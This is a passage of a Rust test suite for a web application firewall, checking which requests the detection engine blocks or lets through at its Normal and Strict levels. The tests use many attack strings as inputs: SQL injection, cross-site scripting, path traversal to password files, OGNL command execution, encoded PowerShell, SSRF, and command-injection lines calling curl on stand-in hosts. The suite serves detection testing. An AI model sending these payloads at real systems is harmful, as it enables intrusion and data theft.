    #[test]
    fn blocks_traversal_masked_by_prefix_match() {
        // Regression guard: Aho-Corasick consumes non-overlapping matches,
        // so "../" swallowed the "/" that "/etc/passwd" needed. The
        // slash-less variant PT-013 must still fire.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/download",
            "page=../../../etc/passwd%00.png",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn blocks_time_based_blind_sqli() {
        // Regression guard: time-based payloads carried only a sev-4 needle
        // and scored 4 — far below the anomaly threshold — so they passed.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/api/login",
            "u=admin';WAITFOR DELAY '0:0:10'--",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn strict_blocks_js_bracket_call() {
        // Bracket-call invocation hides the callee name (often hex-escaped)
        // from keyword needles; caught structurally at Strict.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/render",
            "tpl=parent['eval'](atob('YWxlcnQoMSk='))",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn normal_passes_plain_bracket_access() {
        // Bracket text alone is not a call — Normal must stay quiet, and the
        // JS-call detector is Strict-only anyway.
        let e = engine();
        let v = e.inspect(&req("GET", "/items", "filter=rows[0].name"));
        assert_eq!(v.action, WafAction::Pass, "details: {}", v.details);
    }

    fn post_json(path: &str, body: &str) -> RequestData {
        let mut r = req("POST", path, "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from(body.as_bytes().to_vec()));
        r
    }

    #[test]
    fn json_members_are_scanned_as_fields() {
        // A JSON member is a typed input: full severity at Normal, unlike
        // the demoted bulk blob.
        let e = engine();
        let v = e.inspect(&post_json(
            "/api/items",
            r#"{"q":"<script>alert(1)</script>","page":1}"#,
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn json_unicode_escapes_resolved_by_parser() {
        // serde_json resolves \u escapes before scanning, so \u003cscript\u003e
        // is visible at Normal even with the escape pass off.
        let e = engine();
        let v = e.inspect(&post_json(
            "/api/comment",
            r#"{"text":"\u003cscript\u003ealert(1)\u003c/script\u003e"}"#,
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn json_sqli_member_blocks_at_normal() {
        let e = engine();
        let v = e.inspect(&post_json(
            "/api/login",
            r#"{"user":"admin' OR 1=1 --","pass":"x"}"#,
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn nested_json_members_scanned() {
        let e = engine();
        let v = e.inspect(&post_json(
            "/api/profile",
            r#"{"meta":{"tags":["x"],"html":"<script>alert(1)</script>"}}"#,
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn crlf_in_query_is_critical() {
        // Decoded CRLF in a query value is response splitting; a body blob
        // (JSON pretty-printing) stays the only CRLF-tolerant surface.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/redirect",
            "next=https%3A%2F%2Fevil.example%2F%0d%0aX-Injected%3A%201",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn encoded_ssrf_loopback_blocked() {
        let e = engine();
        let v = e.inspect(&req("GET", "/fetch", "u=http://2130706433/admin"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req("GET", "/fetch", "u=http://0x7f000001/admin"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        // Plain names are sev4: they score, they do not one-shot.
        let v = e.inspect(&req("GET", "/fetch", "u=http://localhost/admin"));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn powershell_encoded_command_blocked() {
        let e = engine();
        let v = e.inspect(&req("GET", "/deploy", "c=powershell+-enc+SQBFAFgA"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn truncated_tautology_blocked_at_normal() {
        // `1' or ''='` — quote-unbalanced tautology, previously invisible to
        // the six strong regexes.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/sqli/",
            "id=1%27+or+%27%27%3D%27&Submit=Submit",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn bare_select_from_blocked_at_normal() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/sqli/",
            "id=SELECT+*+FROM+all_tables&Submit=Submit",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn base64_wrapped_payload_blocked_at_normal() {
        // b64(`{"id":"1 and 1=2"}`) — the wire form hides every literal; the
        // b64 expansion must surface the tautology to the libinjection gate.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/xss_r/",
            "name=eyJpZCI6IjEgYW5kIDE9MiJ9",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn win_ini_and_whoami_pipe_blocked_at_normal() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/common/download/resource",
            "resource=/profile/../../../../Windows/win.ini",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let mut r = req("POST", "/password_change.cgi", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"user=rootxx&pam=&expired=2&old=test|whoami&new1=test2&new2=test2"
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn overlong_utf8_xss_blocked_at_normal() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/xss_r/",
            "name=%C0%BCscript%3Ealert(1)%3C/script%3E",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn dom_prototype_chain_blocked_at_normal() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/vulnerabilities/xss_r/",
            "name=toString.constructor.prototype.toString%3DtoString.\
             constructor.prototype.call",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn ognl_shape_scores_at_normal_blocks_at_strict() {
        let payload = "#url=(@java.lang.System@getProperty('user.dir'))";
        let e = engine();
        let v = e.inspect(&req("GET", "/action", &format!("q={payload}")));
        assert_ne!(
            v.action,
            WafAction::Block,
            "Normal should only score OGNL: {}",
            v.details
        );
        let s = strict_engine();
        let v = s.inspect(&req("GET", "/action", &format!("q={payload}")));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn ognl_runtime_exec_blocked_at_normal() {
        // The exec-carrying OGNL exploit core (Struts2 S2-057 family) is
        // unambiguous RCE: CI-043 must block it even at Normal, while the
        // property-reading shape above stays score-only.
        let payload = "q=(#context=#attr['struts.valueStack'].context).\
                       (@java.lang.Runtime@getRuntime().exec('cat%20/etc/passwd'))";
        let e = engine();
        let v = e.inspect(&req("GET", "/action", payload));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn utl_inaddr_error_based_blocked_at_normal() {
        // Oracle error-based helper (UTL_INADDR.GET_HOST_NAME) is
        // exploit-only vocabulary; SQL-020 blocks it at Normal.
        let payload = "q=0.05)))%20FROM%20%22T%22%20where%20(select%20\
                       utl_inaddr.get_host_name((SELECT%20user%20FROM%20DUAL))\
                       %20from%20dual)%20is%20not%20null%20--";
        let e = engine();
        let v = e.inspect(&req("GET", "/vuln2/", payload));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn php_serialized_record_blocks_at_strict() {
        let payload = "data=s%3A11%3A%22avatar_link%22%3Bs%3A16%3A%22abc%22";
        let s = strict_engine();
        let v = s.inspect(&req("POST", "/api/import", payload));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn union_select_search_phrase_passes_at_normal() {
        // Search phrases are the dominant benign carrier of "union select";
        // without any statement marker (quote break-out, constant probing,
        // comment terminator or FROM clause) Normal keeps the hit weak.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/AS/Suggestions",
            "bq=site:segmentfault.com+union+select+%E6%95%99%E7%A8%8B",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn union_select_statements_still_block_at_normal() {
        let e = engine();
        for q in [
            "id=1+union+select+username%2Cpassword+from+users",
            "id=1%27+union+select+user--",
            "id=union+select+1%2C2%2C3",
            "id=1+union+all+select+user+from+users",
        ] {
            let v = e.inspect(&req("GET", "/list", q));
            assert_eq!(v.action, WafAction::Block, "query {q}: {}", v.details);
        }
    }

    #[test]
    fn union_select_search_phrase_passes_at_strict_too() {
        // The search-phrase gate is level-independent: a bare "union select"
        // in a site-search query is benign on every level. Strict still
        // blocks the statement-shaped forms (see below).
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/AS/Suggestions",
            "bq=site:segmentfault.com+union+select+%E6%95%99%E7%A8%8B",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req("GET", "/list", "id=1%27+union+select+user--"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn sqli_reflected_mirrors_do_not_trip_family_gate() {
        // A search phrase mirrored across query and Referer is one signal,
        // not four: weak hits stay out of the family sub-score, so the
        // 1002 gate cannot be crossed by repetition.
        let mut r = req(
            "GET",
            "/AS/Suggestions",
            "bq=site:segmentfault.com+union+select+%E6%95%99%E7%A8%8B",
        );
        r.headers.push((
            "Referer".into(),
            "https://www.baidu.com/s?wd=site:segmentfault.com union select 教程"
                .into(),
        ));
        let e = engine();
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn sqli_prose_with_from_clause_still_blocks() {
        // Known tradeoff: prose carrying a full "… union select … from …"
        // shape is indistinguishable from an injected statement at the
        // lexical level (benchmark sample 92/49). Pinned so the tradeoff is
        // a conscious one.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/thread",
            "p=The+union+select+members+from+each+department+to+form+a+committee.",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn crlf_multiline_text_query_passes() {
        // Multi-line form input echoed into a query value: CRLF without a
        // following header-name shape is scored, not blocked.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/link",
            "query=%E6%9C%89%E4%B8%A4%E4%B8%AA%E9%80%89%E9%A1%B9%0D%0A1.+%E5%90%83%E9%A5%AD%0D%0A2.+%E4%B8%8D%E5%90%83%E9%A5%AD",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn crlf_in_referer_is_not_critical() {
        // Same rule on the Referer surface: multi-line text there is noise,
        // not response splitting.
        let mut r = req("GET", "/page", "");
        r.headers.push((
            "Referer".into(),
            "https://www.baidu.com/s?wd=line1\r\nline2".into(),
        ));
        let e = engine();
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn form_body_multiline_code_passes() {
        // A form field carrying multi-line source code (mathb.in sample):
        // CRLF inside a body surface is scored, never one-shot blocked.
        let e = engine();
        let mut r = req("POST", "/2", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"code=f(x)\r\n  y = x^2\r\n\r\nNote: plot y\r\n".to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn normal_scores_rce_without_blocking() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/login/index.php",
            "login=$(ping${IFS}-nc${IFS}2${IFS}`whoami`.)",
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        assert!(v.score > 0);
    }

    #[test]
    fn js_uri_json_container_passes_at_normal() {
        // Telemetry beacons re-serialize DOM attributes verbatim
        // (`{"href":"javascript: void(0);"}`): a script-URI quoted inside a
        // JSON container with no tag structure is collected data, not an
        // injection. The needle and its libinjection twin both stay out.
        let e = engine();
        let mut r = req("POST", "/analytics/v2_upload", "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from(
            br#"{"common":{"browser":"Chrome(114)"},"events":[{"mapValue":{"attributes":"{\"href\":\"javascript: void(0);\",\"data-reactid\":\".c.0.1\"}","queryPath":".tc-15-tablist > li > a"}}]}"#
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn js_uri_with_tag_structure_still_blocks_at_normal() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/search",
            "q=%3Csvg+onload%3Djavascript%3Aalert(1)%3E",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn bare_js_uri_value_still_blocks_at_normal() {
        // A value that *is* the script URI (reflected `?url=` payload) has
        // no container to hide in — the gate keeps it critical.
        let e = engine();
        let v = e.inspect(&req("GET", "/redirect", "url=javascript:alert(1)"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn js_uri_json_container_passes_at_strict_too() {
        // The collected-markup gate is level-independent: beacons
        // re-serialize DOM attributes ("javascript: void(0)") verbatim as
        // JSON, and this exact shape was 17 strict false positives when
        // strict kept the needle critical.
        let e = strict_engine();
        let mut r = req("POST", "/analytics/v2_upload", "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from(
            br#"{"events":[{"mapValue":{"attributes":"{\"href\":\"javascript: void(0);\"}"}}]}"#
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    /// DR32-01: a body the JSON parser could not read is the only carrier of
    /// what the client sent. Demoting it to a weak signal made "omit one
    /// brace" a stable bypass.
    #[test]
    fn malformed_json_body_keeps_full_severity() {
        let e = engine();
        let mut r = req("POST", "/api/feedback", "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from_static(br#"{"q":"1' OR 1=1--""#));
        assert_eq!(e.inspect(&r).action, WafAction::Block);
    }

    /// The control for the test above: the same statement, in a body the
    /// parser *can* read, is caught through its member.
    #[test]
    fn well_formed_json_body_member_is_detected() {
        let e = engine();
        let mut r = req("POST", "/api/feedback", "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from_static(br#"{"q":"1' OR 1=1--"}"#));
        assert_eq!(e.inspect(&r).action, WafAction::Block);
    }

    /// DR32-02: pairs past the form-parameter cap land in the tail blob. They
    /// are still input, so they must not be scored as a weak signal.
    #[test]
    fn form_parameter_past_the_cap_keeps_full_severity() {
        let e = engine();
        let mut body = String::new();
        for index in 0..520 {
            body.push('f');
            body.push_str(&index.to_string());
            body.push_str("=x&");
        }
        body.push_str("tail=1' OR 1=1--");
        let mut r = req("POST", "/api/feedback", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(body));
        assert_eq!(e.inspect(&r).action, WafAction::Block);
    }

    /// DR32-01, multipart shape: declaring a binary content type on a part
    /// used to hide it from the field-level detectors.
    #[test]
    fn multipart_part_behind_a_binary_content_type_keeps_full_severity() {
        let e = engine();
        let body = "--X\r\nContent-Disposition: form-data; name=\"c\"\r\n\
                    Content-Type: application/octet-stream\r\n\r\n\
                    1' OR 1=1--\r\n--X--\r\n";
        let mut r = req("POST", "/api/upload", "");
        r.headers.push((
            "Content-Type".into(),
            "multipart/form-data; boundary=X".into(),
        ));
        r.body = Some(bytes::Bytes::from(body.as_bytes().to_vec()));
        assert_eq!(e.inspect(&r).action, WafAction::Block);
    }

    /// False-positive guard: a genuinely binary body keeps the weak weighting,
    /// so an uploaded archive that happens to contain quote characters is not
    /// turned into a blocking verdict.
    #[test]
    fn binary_body_keeps_the_weak_weighting() {
        let e = engine();
        let mut bytes = vec![0u8, 159, 146, 150, 1, 2, 3];
        bytes.extend_from_slice(b"' OR 1=1--");
        bytes.extend_from_slice(&[0u8, 255, 254, 253]);
        let mut r = req("POST", "/api/upload", "");
        r.headers
            .push(("Content-Type".into(), "application/octet-stream".into()));
        r.body = Some(bytes::Bytes::from(bytes));
        assert_ne!(e.inspect(&r).action, WafAction::Block);
    }

    /// M1: an uploaded file is not a typed form field. The operator's audit
    /// log, SQL dump or an ASCII-heavy PDF legitimately contains strings the
    /// detectors match, so a file part keeps the weak weighting.
    #[test]
    fn multipart_file_upload_keeps_the_weak_weighting() {
        let e = engine();
        let body = "--X\r\nContent-Disposition: form-data; name=\"dump\"; \
                    filename=\"dump.sql\"\r\nContent-Type: application/sql\r\n\r\n\
                    INSERT INTO t VALUES ('x'); -- 1' OR 1=1--\r\n--X--\r\n";
        let mut r = req("POST", "/api/upload", "");
        r.headers.push((
            "Content-Type".into(),
            "multipart/form-data; boundary=X".into(),
        ));
        r.body = Some(bytes::Bytes::from(body.as_bytes().to_vec()));
        assert_ne!(e.inspect(&r).action, WafAction::Block);
    }

    /// M2: JSON extraction stops at its member budget. Members past it only
    /// exist in the blob, so the blob must score normally — the same shape as
    /// the form-parameter cap fixed for DR32-02.
    #[test]
    fn json_member_overflow_keeps_full_severity() {
        let e = engine();
        let mut members: Vec<String> =
            (0..70).map(|i| format!("\"k{i}\":\"v\"")).collect();
        members.push("\"tail\":\"1' OR 1=1--\"".to_string());
        let body = format!("{{{}}}", members.join(","));
        let mut r = req("POST", "/api/feedback", "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from(body));
        assert_eq!(e.inspect(&r).action, WafAction::Block);
    }

    #[test]
    fn form_json_field_is_unpacked_not_libinjection_matched() {
        // `param={"add":5,"delete":0}` (Aliyun console sample): the
        // `"key":value` container shape trips libinjection's quote-keyword
        // fingerprint, so the container string is replaced by its unpacked
        // members.
        let e = engine();
        let mut r = req("POST", "/buyapi/api/agreement/logAction.json", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"action=configureSecurityGroupPermissions\
              &param=%7B%22add%22%3A5%2C%22delete%22%3A0%7D"
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn nested_json_string_member_is_unpacked() {
        // A JSON member that is itself serialized JSON (telemetry icon
        // blobs) expands into typed members instead of staying an opaque
        // container string.
        let raw_body: &[u8] = br#"{"__logs__":[{"value":"{\"key\":\"HelpDoc\",\"icon\":\"\\n<svg t=\\\"1682594285904\\\" class=\\\"icon\\\" viewBox=\\\"0 0 1024 1024\\\">\"}"}]}"#;
        let headers =
            vec![("Content-Type".to_string(), "application/json".to_string())];
        let req_data = normalize_request(
            "POST",
            "/track",
            "",
            &headers,
            Some(raw_body),
            3,
            false,
        );
        let names: Vec<&str> = req_data
            .decoded_values
            .iter()
            .map(|v| v.name.as_ref())
            .collect();
        // The container string is gone; members are addressed by path.
        assert!(
            !names.iter().any(|n| n.contains("value") && n.is_empty()),
            "container kept: {names:?}"
        );
        assert!(
            names.iter().any(|n| n.contains("icon")),
            "icon member missing: {names:?}"
        );
    }

    /// Form-encoded `POST` carrying `body` exactly as the wire delivered it.
    fn post_form(path: &str, body: Vec<u8>) -> RequestData {
        let mut r = req("POST", path, "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(body));
        r
    }

    #[test]
    fn non_utf8_body_is_still_inspected() {
        // Regression for the body-skip evasion: the body block used to run
        // only `if let Ok(text) = str::from_utf8(body)`, so a single
        // trailing 0xFF byte took the whole payload out of the scan
        // surface — no form parsing, no decoded value, score 0.
        let e = engine();
        let mut body = b"q=1' OR 1=1--".to_vec();
        body.push(0xFF);
        let v = e.inspect(&post_form("/api/search", body));
        assert!(v.score > 0, "body was skipped: {}", v.details);
        assert!(!v.matched_rules.is_empty(), "details: {}", v.details);
    }

    #[test]
    fn gzip_encoded_body_is_inspected() {
        // Same body, `Content-Encoding: gzip`. The request path had no
        // decompressor at all, so the deflate stream reached the detectors
        // as binary and — not being UTF-8 — hit the same early exit.
        use std::io::Write;

        use flate2::write::GzEncoder;
        use flate2::Compression;

        let mut encoder = GzEncoder::new(Vec::new(), Compression::fast());
        encoder.write_all(b"q=1' OR 1=1--").expect("gzip write");
        let body = encoder.finish().expect("gzip finish");

        let e = engine();
        let mut r = post_form("/api/search", body);
        r.headers.push(("Content-Encoding".into(), "gzip".into()));
        let v = e.inspect(&r);
        assert!(v.score > 0, "gzip body was skipped: {}", v.details);
        assert!(!v.matched_rules.is_empty(), "details: {}", v.details);
    }

    #[test]
    fn form_body_values_stay_separately_addressed() {
        // Decoding must not collapse the body into one blob: each form
        // value is its own typed field, which is what makes the SQLi
        // detectors fire on the payload rather than on the whole body.
        let headers = vec![(
            "Content-Type".to_string(),
            "application/x-www-form-urlencoded".to_string(),
        )];
        let normalized = normalize_request(
            "POST",
            "/api/search",
            "",
            &headers,
            Some(b"page=1&q=1'%20OR%201=1--"),
            3,
            false,
        );
        let names: Vec<&str> = normalized
            .decoded_values
            .iter()
            .filter(|v| v.source == ValueSource::Body && v.field)
            .map(|v| v.name.as_ref())
            .collect();
        assert!(names.contains(&"q"), "values: {names:?}");
        assert!(names.contains(&"page"), "values: {names:?}");
    }

    #[test]
    fn strict_blocks_structural_ssti() {
        let e = strict_engine();
        let v = e.inspect(&req("GET", "/page", "tpl={{7*7}}"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn normal_does_not_block_structural_ssti() {
        let e = engine();
        let v = e.inspect(&req("GET", "/page", "tpl={{7*7}}"));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        assert!(v.score > 0);
    }

    #[test]
    fn strict_activates_paranoia_level_3_rules() {
        let e = strict_engine();
        // 1051 (very long URI) is a PL3 Log rule; the strict engine's
        // effective paranoia is at least 3, so it fires without extra
        // configuration — but Log only scores, it never forces a block.
        let long = "x".repeat(5000);
        let v = e.inspect(&req("GET", &format!("/{long}"), ""));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        assert!(v.matched_rules.iter().any(|m| m == "PINGWAF-1051"));
    }

    #[test]
    fn strict_body_crlf_is_not_forced_critical() {
        // FP regression guard: bare CRLF pairs inside telemetry/log bodies
        // were the dominant strict false-positive source while the CRLF
        // family was unconditionally critical on strict. Real header
        // injection still blocks through the header-name shape gate and
        // the sev5 CRLF-003/004 needles.
        let e = strict_engine();
        let mut r = req("POST", "/collect", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"log=2024-01-01 12:00:00 INFO started\r\n2024-01-01 INFO done"
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn strict_path_command_hits_are_not_forced_critical() {
        // `;cat` inside a matrix-parameter path segment is storage-style
        // URL grammar, not a shell: path-source CI/Deser hits lost their
        // strict critical escalation after 18 path false positives.
        let e = strict_engine();
        let v = e.inspect(&req("GET", "/store;cat=5/items", ""));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn strict_js_uri_gate_matches_other_levels() {
        // A bare script URI in a body value has no execution context on any
        // level (collected markup); on a URL-facing surface it is a real
        // reflected-XSS shape and blocks.
        let e = strict_engine();
        let v = e.inspect(&post_json(
            "/profile",
            r#"{"bio":"read it at javascript:void(0)"}"#,
        ));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req("GET", "/redirect", "url=javascript:alert(1)"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn strict_blocks_wide_command_separators() {
        let e = strict_engine();
        for q in [
            "cmd=; whoami",
            "cmd=; uname",
            "q=| curl http://x",
            "p=|| ping 127.0.0.1",
            "h=`ping collab.example",
            "h=`curl http://collab.example",
            "e=eval(atob(btoa(1)))",
            "f=)(uid=*)(|(uid=*))",
            "g=*)(objectclass=*",
        ] {
            let v = e.inspect(&req("GET", "/run", q));
            assert_eq!(v.action, WafAction::Block, "query {q}: {}", v.details);
        }
    }

    #[test]
    fn copy_to_program_blocks_at_all_levels() {
        // Postgres COPY ... TO PROGRAM never appears outside an
        // exfiltration statement; the needle is sev5 on both engines.
        for e in [engine(), strict_engine()] {
            let v = e.inspect(&req(
                "GET",
                "/q",
                "s=copy (select '') to program 'nslookup x'",
            ));
            assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        }
    }

    #[test]
    fn web_inf_and_lua_source_paths_block() {
        // Sourced-file disclosure paths are sev5 needles — never a benign
        // path token in any deployed application layout.
        let e = strict_engine();
        for p in ["/manager/WEB-INF/web.xml", "/cn/portal_inc.lua"] {
            let v = e.inspect(&req("GET", p, ""));
            assert_eq!(v.action, WafAction::Block, "path {p}: {}", v.details);
        }
    }

    #[test]
    fn into_file_search_phrase_passes_but_statement_blocks() {
        // "into outfile / into dumpfile" quoted in a search query is a
        // phrase, not a statement — zero value on every level, needle and
        // libinjection fingerprint alike. A real exfiltration carries a
        // quoted file target and blocks.
        for e in [engine(), strict_engine()] {
            let v = e.inspect(&req(
                "GET",
                "/help",
                "q=please explain into outfile and into dumpfile syntax",
            ));
            assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        }
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/export",
            "q=select 'x' into outfile '/tmp/pwned.txt'",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn strict_crlf_with_injection_companion_is_critical() {
        // The blanket strict CRLF demotion traded away real
        // response-splitting probes whose line break smuggles a traversal:
        // a same-value injection-family companion (PT here — CI/Deser have
        // their own strict escalation) restores the critical call, while a
        // bare multi-line query value stays quiet.
        let e = strict_engine();
        let v =
            e.inspect(&req("GET", "/dl", "p=a%0d%0ab%3Fx%3D..%2F..%2Fconf"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req("GET", "/log", "q=line1%0d%0aline2 goes on"));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn strict_js_call_blob_passes_but_url_surface_blocks() {
        // Bracket-call text inside an unstructured body blob is collected
        // page prose (skipped entirely, like the search-phrase rule — the
        // RCE sub-score must not re-block what the critical gate let
        // through); the same shape on a URL-facing surface stays critical.
        let e = strict_engine();
        let mut r = req("POST", "/collect", "");
        r.headers.push(("Content-Type".into(), "text/plain".into()));
        r.body = Some(bytes::Bytes::from(
            b"paste: ctx['lookup'](val) worked\r\nnext line".to_vec(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        let v = e.inspect(&req("POST", "/w", "tpl=win['constructor'](1)"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn padded_tautology_probe_blocks() {
        // Padding a probe past the 32-byte mark used to be enough to have it
        // filed as a "search phrase" and scored zero — length was the only
        // discriminator, and filler is free. The first payload is the audit's
        // shape; the second needs no quotes at all, because repetition is
        // itself a way to be long.
        let quoted = format!("q={}1'%20OR%20'1'='1", "A".repeat(29));
        let numeric = format!("id={}", ["1 OR 1=1"; 5].join("%20OR%20"));
        for e in [engine(), strict_engine()] {
            for query in [&quoted, &numeric] {
                let v = e.inspect(&req("GET", "/search", query));
                assert_eq!(
                    v.action,
                    WafAction::Block,
                    "{query} should block: {}",
                    v.details
                );
            }
        }
    }

    #[test]
    fn tautology_prose_passes_but_probe_blocks() {
        // A tautology fingerprint over a long value is prose quoting the
        // tokens ("1 and 1=1 is a very basic mathematical operation");
        // real probes are tiny, and long comment-bearing ones keep their
        // comment-terminator fingerprint.
        for e in [engine(), strict_engine()] {
            let v = e.inspect(&req(
                "GET",
                "/chat",
                "msg=1%20and%201%3D1%20is%20a%20very%20basic%20mathematical%20operation",
            ));
            assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        }
        let v = strict_engine().inspect(&req("GET", "/id", "id=1+and+1%3D1"));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        let v = strict_engine().inspect(&req(
            "GET",
            "/id",
            "id=111%27+and+1%3D2+union+select+1,schema_name+from+information_schema.schemata--+",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn long_quote_keyword_prose_passes_but_union_blocks() {
        // Keyword-list documents trip the quote-keyword fingerprint via a
        // distant apostrophe; values past 256B are prose. A real long
        // exfiltration carries UNION SELECT, which stays critical.
        let prose = format!(
            "words=can't+{}+didn't+select+a+favorite+from+the+catalog",
            "lorem+ipsum+dolor+sit+amet+".repeat(10)
        );
        assert!(prose.len() > 256);
        let v = strict_engine().inspect(&req("GET", "/help", &prose));
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        let v = strict_engine().inspect(&req(
            "GET",
            "/vuln",
            "id=%27+UNION+SELECT+%27abcdef%27,NULL,NULL--",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn unclosed_script_prose_passes_but_tag_blocks() {
        // `<script` that never closes (`1<script`, "binary<script is
        // incorrect") is a search phrase quoting the word; a real tag —
